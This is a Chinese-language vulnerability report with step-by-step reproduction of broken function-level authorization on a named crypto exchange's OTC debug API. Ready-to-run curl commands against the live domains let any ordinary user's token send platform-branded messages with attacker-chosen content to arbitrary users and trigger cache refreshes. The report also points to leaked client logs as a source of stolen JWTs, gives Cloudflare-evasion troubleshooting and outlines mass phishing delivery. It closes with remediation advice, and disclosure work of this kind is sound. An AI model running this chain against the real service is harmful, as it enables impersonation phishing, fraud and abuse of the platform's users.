# BitradeX OTC debug 命名空间越权（功能级鉴权缺失 + uid 不绑定 + 消息内容可控 + 缓存刷新控制面暴露）

## 结论

`app.bitradex.ai` 与 `www.bitradex.ai` 的 OTC 调试控制器 `/v1/otc/debug/v1/*` 与普通用户网关共用鉴权面，
只校验"是否登录"、不校验角色；`send-scene` / `send` 的 `uid` 参数也不与当前登录用户绑定，
`variables` 由请求体直接决定并被官方模板渲染。任一普通用户 JWT（`accountLevel=1`）即可：

1. `GET  /v1/otc/debug/v1/message/scenes` —— 列出全部业务消息场景、模板编码、默认渠道与默认模板变量；
2. `POST /v1/otc/debug/v1/message/send-scene` —— 以平台官方渠道向**任意 uid** 发送站内信/邮件/推送/短信；
3. `POST /v1/otc/debug/v1/message/send` —— 同上，但直接指定 `templateCode`（绕过 scene 白名单更灵活）；
4. `POST /v1/otc/debug/v1/cache/refresh` —— 触发 OTC 缓存刷新，返回 `code:0`。

定性：Broken Access Control / Broken Function Level Authorization（功能级越权）/ 内部调试面暴露，
叠加消息通道滥用（冒充官方通知的钓鱼投递面）。

**为什么 debug 命名空间能出网**：该网关有路径关键词守卫，但白名单只覆盖 `internal/admin/test/job/tool/actuator`，
**不含 `debug`**。所以 `/v1/otc/debug/v1/*` 直接落到用户网关，只受 `isLogin` 约束。
→ 通用打法：对 `/<svc>/debug/v1/*`、`/<svc>/dev/*`、`/<svc>/mock/*` 这类"看起来应该内网"的命名空间
做「匿名 401 vs 普通用户 code:0」对照，比 enumeration 猜词更值钱。

## 前置条件

- 任一有效普通用户 `accessToken`（JWT），通过 `Authorization: Bearer <token>` 提交；**不需要管理员**。
  - 典型来源：匿名可读对象存储中的客户端日志导出包（`app/user/rpt/*.zip` 日志明文含 `Bearer eyJ...`）。
- 必须带浏览器 `User-Agent`，否则 Cloudflare 前置返回 456。
- `app.bitradex.ai` 直连最稳；`www.bitradex.ai` 在 `/v1/otc/debug/*` 上实测同样可用（但 www 部分 `/v1/spot/*` 路径会 444）。
- 请求头 `Content-Type: application/json`；目标 uid 只需是一个存在的平台用户 uid。
- **不要带 `user-id` / `account-id` 头**：该网关对非空 `user-id` 统一 499 Illegal request。
- 自控两个普通账号（A/B）即可完成闭环验证，无需触碰真实用户。

## 复现步骤

### 0) 通用请求头

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://app.bitradex.ai'
TOKEN='<普通用户 JWT>'
# 移动端形态接口（部分 app 路径）另需：
#   -H 'device: app' -H 'lang: en'
```

### 1) 阴性对照：无 token 必须 401

```bash
curl -sk -A "$UA" "$BASE/v1/otc/debug/v1/message/scenes"
# 200 {"code":401,"msg":"Login expired..."} / {"code":401,"msg":"Token expire."}
```

证明接口不是完全公开的，同时说明网关层只做"登录校验"。

### 2) 普通用户读取消息场景与模板变量

```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$BASE/v1/otc/debug/v1/message/scenes"
```

实测回显（节选，字段名保持原样；共 7 个场景）：

```json
{
  "code": 0,
  "data": [
    {
      "scene": "order_create",
      "description": "订单创建通知",
      "templateCode": "otc_order_create_notice",
      "defaultChannels": ["IM", "EMAIL"],
      "defaultVariables": {
        "orderId": "9000000000000000001",
        "cryptoAmount": "100",
        "cryptoUnit": "USDT"
      }
    }
  ]
}
```

判据：HTTP 200 + `code:0` + `data[]` 中含 `scene/templateCode/defaultChannels/defaultVariables`。

### 3) 给自己发（先做可逆自测，确认功能本身可用）

```bash
curl -sk -A "$UA" -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/message/send-scene" \
  -d '{"uid":<自己uid>,"scene":"order_create","channels":["IM"],
       "variables":{"orderIdMark":"DBGMSG-SELF-<随机串>"}}'
# 200 {"code":0,"data":{},"msg":"Success."}
```

回读自己的站内信，确认新增记录且 `content` 中含注入标记：

```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$BASE/v1/message/private/user-letter/list?pageNo=1&pageSize=3"
# 200 total=N+1，首条 data[0].id=<雪花id>，content 含 DBGMSG-SELF-<随机串>
```

### 4) 跨 uid 发送 —— 指定 templateCode + 注入 variables（核心证据）

用 A 的 token 给 B（另一个自控账号）发：

```bash
curl -sk -A "$UA" -X POST \
  -H "Authorization: Bearer <A的token>" \
  -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/message/send" \
  -d '{"uid":<B的uid>,
       "templateCode":"otc_order_create_notice",
       "channels":["IM"],
       "variables":{"orderIdMark":"DBGMSG-CROSS-<随机串>",
                    "orderId":"9000000000000000002",
                    "cryptoAmount":"1",
                    "fiatAmount":"7.2"}}'
# 200 {"code":0,"data":{},"msg":"Success."}
```

**判据必须做写后回读**（只看 code:0 不够）：

```bash
curl -sk -A "$UA" -H "Authorization: Bearer <B的token>" \
  "$BASE/v1/message/private/user-letter/list?pageNo=1&pageSize=3"
# 200 total=M+1（实测 5→6），首条 id=<新雪花id>，content 含 DBGMSG-CROSS-<随机串>
```

要点：
- 收件人 `uid` 完全由请求体决定，与 token 主体无关 ⇒ 无归属校验；
- `variables` 的值被渲染进官方模板正文 ⇒ **消息内容由攻击者控制**（可插入链接/数字/金额等诱导文案）；
- 发送方 = 平台官方模板与官方渠道，收件方无法从内容上分辨真伪 ⇒ 钓鱼可行；
- `channels` 实测接受 `IM` / `EMAIL` / `PUSH` / `SMS`（以 scenes 返回的 `defaultChannels` 为准）。

### 5) 缓存刷新（无副作用，最轻量的越权证明）

```bash
# app 入口
curl -sk -A "$UA" -X POST \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/cache/refresh" -d '{}'
# 200 {"code":0,"msg":"Success.","msgInfo":{"template":"Success."},"data":{},"ts":<毫秒>}

# 阴性对照：去掉 Authorization
curl -sk -A "$UA" -X POST -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/cache/refresh" -d '{}'
# {"code":401,"msg":"Token expire."}

# www 入口（同 token，iPhone UA）
curl -sk -A 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1' \
  -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  "https://www.bitradex.ai/v1/otc/debug/v1/cache/refresh" -d '{}'
# 200 {"code":0,"msg":"Success.","data":{}}

# 错误方法探针：证明路由存在、方法匹配后才进入业务层
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$BASE/v1/otc/debug/v1/cache/refresh"
# {"code":400,"msg":"Request error."}
```

### 6) 对照实验（把"越权"和"参数错误"区分开）

| 请求 | 期望 | 含义 |
|---|---|---|
| 无 Authorization + scenes | `{"code":401,...}` | 仅要求登录态 |
| 普通用户 token + scenes | `code:0` + 场景清单 | 无角色校验 |
| 普通用户 token + send-scene，uid=自己 | `code:0` + 回读可见 | 功能本身可用 |
| 普通用户 token + send/send-scene，uid=他人 | `code:0` + **对方回读可见** | **无归属校验 + 消息落地 ⇒ 越权成立** |
| 无 Authorization + cache/refresh | `{"code":401,...}` | 排除匿名放行 |
| 普通用户 token + cache/refresh（app/www） | `code:0` | 调试控制面对全体注册用户开放 |
| GET cache/refresh（错误方法） | `{"code":400,"msg":"Request error."}` | 路由存在，非"万能 0 回显" |
| 不存在的 scene | 非 0 code + 场景错误提示 | 参数校验存在 |

## 通道与影响

- 可用业务场景（如 `order_create`）伪造官方通知，对任意平台用户实施钓鱼/诈骗/骚扰；
  配合 uid 清单泄露（如全站邀请关系导出接口）可做**批量投递**。
- `variables` 内容可定制，攻击者可控制文案与链接 ⇒ 社工诱导成功率显著高于裸 SMTP 钓鱼。
- SMS/EMAIL 为有偿通道，可被用于消耗短信与邮件配额、损害发件域信誉。
- `/cache/refresh` 可被任意注册用户反复调用，属控制面滥用（缓存击穿/后端压力），建议只在验证时打 1～2 次。
- 验证时只用 IM/EMAIL 打自己控制的测试账号，禁止对真实用户批量发送；不做任何写资金动作。

## 失败排查

1. **401 Token expire / Login expired**：token 过期；或 SPA 内 token 带前缀，需去掉 `Bearer ` 前缀重复试。
2. **Cloudflare 456 / 403 / 444**：缺浏览器 UA，或走了 www 前置被拦；改用直连 `app.bitradex.ai` + 完整 Chrome UA（www 与 app 是同一网关，token 通用）。
3. **499 Illegal request**：带了 `user-id` / `account-id` 头，去掉。
4. **code 非 0、提示场景不存在**：`scene` 拼写/大小写必须与 scenes 返回完全一致；或该部署未启用的 scene，换 `send` + 显式 `templateCode`。
5. **只有 scenes 可用、send 失败**：可能是通道白名单，逐通道试并记录。
6. **cache/refresh 返回 400 Request error**：方法/Content-Type 不对（必须 POST + `application/json`），或路径拼写错误。
7. **收到 code:0 但回读没有新消息**：可能落到非 IM 通道（EMAIL/PUSH/SMS），或回读用的账号不是请求体里的 uid；
   **必须用收件人自己的 token 回读 `/v1/message/private/user-letter/list` 才算证据闭环**。
8. 不要把"匿名能读 scenes"当作唯一结论 —— 必须配跨 uid 发送 + 收件方回读，或 cache/refresh 的 code:0 + 401 对照才能定性。

## 修复建议（给防守方）

- debug/内部接口不应挂在用户网关路由下；独立到内网或独立鉴权域。
- 网关关键词守卫补上 `debug`（并改为默认拒绝 + 白名单放行）。
- 增加角色/权限校验（运营/测试角色），而非仅 `isLogin`。
- `uid` 与当前会话主体绑定，禁止自由传参；写操作加审计与频控。
- `send-scene`/`send` 增加场景白名单 + 渠道白名单 + 速率限制与告警；`/cache/refresh` 加权限门与调用频控。
